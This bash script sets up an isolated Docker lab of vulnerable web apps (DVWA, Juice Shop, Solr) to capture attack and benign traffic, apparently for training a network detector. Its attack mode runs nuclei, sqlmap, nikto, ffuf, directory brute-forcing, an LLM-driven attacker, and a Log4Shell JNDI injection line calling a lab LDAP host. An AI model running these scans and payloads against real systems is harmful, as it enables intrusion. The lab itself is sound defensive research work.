#!/usr/bin/env bash
# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
# Doc 63 §3 P3: the local web-attack lab (operator-approved 2026-12-01). Everything runs in a Colima VM on this Mac,
# on ONE Docker network created with --internal: no route to the internet, so targets and attackers only reach each
# other. Images are built/pulled BEFORE they are attached to it. Traffic is captured by a tcpdump sidecar that shares
# each target's network namespace (real Ethernet frames, lab addresses 172.31.50.0/24 only). Captures stay local in
# ~/.cache/hookprobe-neuro/lab/pcap; only aggregates are ever published.
#
# Usage:
#   lab.sh up                       build helper images, pull targets, create the network, start targets + sidecars
#   lab.sh benign <minutes> <tag>   a benign client browses the targets' normal pages (the false-alarm baseline)
#   lab.sh attack <tool> <tag>      run one attacker: nuclei | nuclei-cves | sqlmap | dirbust | log4shell (dev)
#                                   held-out (doc 64): nikto | ffuf | ai-agent
#   lab.sh benign2 <minutes> <tag>  a second benign client: logs in, searches, browses APIs (held-out baseline)
#   lab.sh build-heldout            build the held-out attacker images (nikto, ffuf) while the build has internet
#   lab.sh build-browser            build the headless-browser image (Alpine chromium; doc 66 addendum)
#   lab.sh browse <minutes> <tag>   a real headless browser loads the targets' pages (benign burst baseline)
#   lab.sh stop-capture <tag>       stop the sidecars of a capture (closes the pcaps)
#   lab.sh down                     stop and remove the lab containers and network (images kept)
set -euo pipefail
L=~/.cache/hookprobe-neuro/lab
export PATH=$L/bin:$L/lima/bin:$PATH COLIMA_HOME=$L/colima-home LIMA_HOME=$L/lima-home
export DOCKER_HOST=unix://$COLIMA_HOME/default/docker.sock
NET=hplab; SUBNET=172.31.50.0/24
HERE=$(cd "$(dirname "$0")" && pwd)
PCAP=$L/pcap; mkdir -p "$PCAP"
# target name | image | platform | ip | port
TARGETS="dvwa|vulnerables/web-dvwa:latest|linux/amd64|172.31.50.10|80
juice|bkimminich/juice-shop:latest|linux/arm64|172.31.50.11|3000
solr|vulhub/solr:8.11.0|linux/amd64|172.31.50.12|8983"

up() {
  docker build -q -t hplab/tcpdump - <<'EOF'
FROM alpine:3.20
RUN apk add --no-cache tcpdump
EOF
  docker build -q -t hplab/sqlmap - <<'EOF'
FROM python:3.12-alpine
RUN pip install --no-cache-dir sqlmap
EOF
  docker build -q -t hplab/client - <<'EOF'
FROM alpine:3.20
RUN apk add --no-cache curl
EOF
  # nuclei: the official linux build (checksum-verified on the host), templates mounted read-only at run time
  docker build -q -t hplab/nuclei -f - "$L/nuclei-linux" <<'EOF'
FROM alpine:3.20
COPY nuclei /usr/local/bin/nuclei
EOF
  echo "$TARGETS" | while IFS='|' read -r n img plat ip port; do docker pull -q --platform "$plat" "$img"; done
  docker network inspect $NET >/dev/null 2>&1 || docker network create --internal --subnet $SUBNET $NET
  echo "$TARGETS" | while IFS='|' read -r n img plat ip port; do
    docker rm -f "hp-$n" >/dev/null 2>&1 || true
    if [ "$n" = solr ]; then   # skip the image's first-run demo setup (it hangs under Rosetta, bound to localhost)
      docker run -d --name "hp-$n" --platform "$plat" --network $NET --ip "$ip" --entrypoint solr "$img" -f -force -p 8983 >/dev/null
    else
      docker run -d --name "hp-$n" --platform "$plat" --network $NET --ip "$ip" "$img" >/dev/null
    fi
  done
  echo "lab up: $(docker ps --filter name=hp- --format '{{.Names}}' | tr '\n' ' ')"
}

capture() {  # capture <tag>: one sidecar per target, one pcap per target
  echo "$TARGETS" | while IFS='|' read -r n img plat ip port; do
    docker rm -f "hpcap-$1-$n" >/dev/null 2>&1 || true
    docker run -d --name "hpcap-$1-$n" --network "container:hp-$n" -v "$PCAP:/cap" hplab/tcpdump \
      tcpdump -i eth0 -s 0 -U -w "/cap/$1-$n.pcap" >/dev/null
  done
  sleep 2
}

stop_capture() {
  echo "$TARGETS" | while IFS='|' read -r n img plat ip port; do docker stop "hpcap-$1-$n" >/dev/null 2>&1 || true; docker rm "hpcap-$1-$n" >/dev/null 2>&1 || true; done
  ls -l "$PCAP"/"$1"-*.pcap
}

benign() {  # benign <minutes> <tag>: normal page loads with human-like pauses
  capture "$2"
  docker run --rm --network $NET hplab/client sh -c '
    end=$(( $(date +%s) + '"$1"' * 60 ))
    while [ $(date +%s) -lt $end ]; do
      for u in http://172.31.50.10/login.php http://172.31.50.10/dvwa/css/main.css http://172.31.50.11:3000/ \
               http://172.31.50.11:3000/rest/products/search?q=apple http://172.31.50.11:3000/api/Products/1 \
               http://172.31.50.12:8983/solr/ "http://172.31.50.12:8983/solr/admin/cores?action=STATUS"; do
        curl -s -m 15 -o /dev/null -A "Mozilla/5.0 (X11; Linux) Firefox/128.0" "$u"; sleep $(( RANDOM % 7 + 2 ))
      done
    done'
  stop_capture "$2"
}

attack() {  # attack <tool> <tag>
  capture "$2"
  case "$1" in
    nuclei)      docker run --rm --network $NET -v "$L/nuclei-templates:/t:ro" hplab/nuclei nuclei -duc -silent -t /t/http \
                   -u http://172.31.50.10 -u http://172.31.50.11:3000 -u http://172.31.50.12:8983 -rl 150 -timeout 5 || true ;;
    nuclei-cves) docker run --rm --network $NET -v "$L/nuclei-templates:/t:ro" hplab/nuclei nuclei -duc -silent -t /t/http/cves \
                   -u http://172.31.50.12:8983 -u http://172.31.50.11:3000 -rl 150 -timeout 5 || true ;;
    sqlmap)      docker run --rm --network $NET hplab/sqlmap sqlmap --batch --level 3 --risk 2 \
                   -u "http://172.31.50.11:3000/rest/products/search?q=apple" || true ;;
    dirbust)     docker run --rm --network $NET -v "$L/nuclei-templates:/t:ro" hplab/client sh -c \
                   'for p in $(find /t/http -name "*.yaml" | head -3000 | xargs -n1 basename | sed "s/\.yaml$//"); do
                      for b in http://172.31.50.10 http://172.31.50.11:3000; do curl -s -o /dev/null "$b/$p"; done; done' || true ;;
    log4shell)   docker run --rm --network $NET hplab/client sh -c \
                   'for i in $(seq 1 20); do curl -g -s -o /dev/null "http://172.31.50.12:8983/solr/admin/cores?action=\${jndi:ldap://172.31.50.99:1389/a$i}"; sleep 1; done' || true ;;
    nikto)       for t in http://172.31.50.10 http://172.31.50.11:3000 http://172.31.50.12:8983; do
                   docker run --rm --network $NET hplab/nikto perl /opt/nikto/program/nikto.pl -h "$t" -nointeractive -maxtime 600s || true; done ;;
    ffuf)        for t in http://172.31.50.10 http://172.31.50.11:3000; do
                   docker run --rm --network $NET hplab/ffuf ffuf -s -w /w/common.txt -u "$t/FUZZ" -mc all -fc 404 -rate 100 || true; done ;;
    ai-agent)    docker rm -f hp-agent >/dev/null 2>&1 || true
                 docker run -d --name hp-agent --network $NET hplab/client sleep infinity >/dev/null
                 for t in http://172.31.50.10 http://172.31.50.11:3000 http://172.31.50.12:8983; do
                   python3 -I "$HERE/ai_agent.py" --llm "${AGENT_LLM:-http://127.0.0.1:8099}" --container hp-agent --target "$t" \
                     --steps "${AGENT_STEPS:-60}" --style "${AGENT_STYLE:-plain}" --log "$PCAP/$2-agent.jsonl" || true; done
                 docker rm -f hp-agent >/dev/null ;;
    *) echo "unknown tool $1"; exit 2 ;;
  esac
  stop_capture "$2"
}

build_heldout() {
  docker build -q -t hplab/nikto - <<'EOF2'
FROM alpine:3.20
RUN apk add --no-cache perl perl-net-ssleay git && git clone --depth 1 --branch 2.5.0 https://github.com/sullo/nikto /opt/nikto
EOF2
  docker build -q -t hplab/ffuf -f - "$L/ffuf-linux" <<'EOF2'
FROM alpine:3.20
COPY ffuf /usr/local/bin/ffuf
COPY common.txt /w/common.txt
EOF2
}

benign2() {  # benign2 <minutes> <tag>: login, searches with ordinary words, API browsing, Solr queries
  capture "$2"
  docker run --rm --network $NET hplab/client sh -c '
    end=$(( $(date +%s) + '"$1"' * 60 )); words="apple banana juice lemon book water green orange coffee tea"
    while [ $(date +%s) -lt $end ]; do
      curl -s -m 15 -o /dev/null -c /tmp/c -b /tmp/c http://172.31.50.10/login.php
      curl -s -m 15 -o /dev/null -c /tmp/c -b /tmp/c -d "username=admin&password=password&Login=Login" http://172.31.50.10/login.php
      curl -s -m 15 -o /dev/null -b /tmp/c http://172.31.50.10/index.php; curl -s -m 15 -o /dev/null -b /tmp/c http://172.31.50.10/instructions.php
      for w in $words; do
        curl -s -m 15 -o /dev/null "http://172.31.50.11:3000/rest/products/search?q=$w"; sleep $(( RANDOM % 5 + 1 ))
        curl -s -m 15 -o /dev/null "http://172.31.50.12:8983/solr/admin/info/system?wt=json"; sleep $(( RANDOM % 4 + 1 ))
      done
      for i in 1 2 3 4 5 6; do curl -s -m 15 -o /dev/null "http://172.31.50.11:3000/api/Products/$i"; curl -s -m 15 -o /dev/null "http://172.31.50.11:3000/rest/products/$i/reviews"; sleep 2; done
      curl -s -m 15 -o /dev/null http://172.31.50.11:3000/api/Quantitys/; curl -s -m 15 -o /dev/null http://172.31.50.11:3000/rest/languages
    done'
  stop_capture "$2"
}

browse() {  # browse <minutes> <tag>: a real headless browser (cold cache, a fresh process per page) loads the targets' pages
  capture "$2"
  docker run --rm --network $NET --shm-size 256m hplab/browser sh -c '
    end=$(( $(date +%s) + '"$1"' * 60 ))
    while [ $(date +%s) -lt $end ]; do
      for u in http://172.31.50.10/login.php http://172.31.50.10/setup.php http://172.31.50.11:3000/ \
               "http://172.31.50.11:3000/#/search?q=apple" http://172.31.50.11:3000/#/about http://172.31.50.12:8983/solr/; do
        timeout 40 chromium-browser --headless=new --no-sandbox --disable-gpu --disable-dev-shm-usage --no-first-run \
          --virtual-time-budget=15000 --dump-dom "$u" > /dev/null 2>&1; sleep $(( RANDOM % 6 + 2 ))
      done
    done'
  stop_capture "$2"
}

build_browser() {
  docker build -q -t hplab/browser - <<'EOF2'
FROM alpine:3.20
RUN apk add --no-cache chromium font-noto
EOF2
}

down() {
  docker ps -a --filter name=hp --format '{{.Names}}' | xargs -r docker rm -f >/dev/null
  docker network rm $NET >/dev/null 2>&1 || true
}

case "${1:-}" in
  up) up ;; build-heldout) build_heldout ;; build-browser) build_browser ;; browse) browse "$2" "$3" ;; benign2) benign2 "$2" "$3" ;; benign) benign "$2" "$3" ;; attack) attack "$2" "$3" ;; stop-capture) stop_capture "$2" ;; down) down ;;
  *) sed -n '2,17p' "$0"; exit 2 ;;
esac
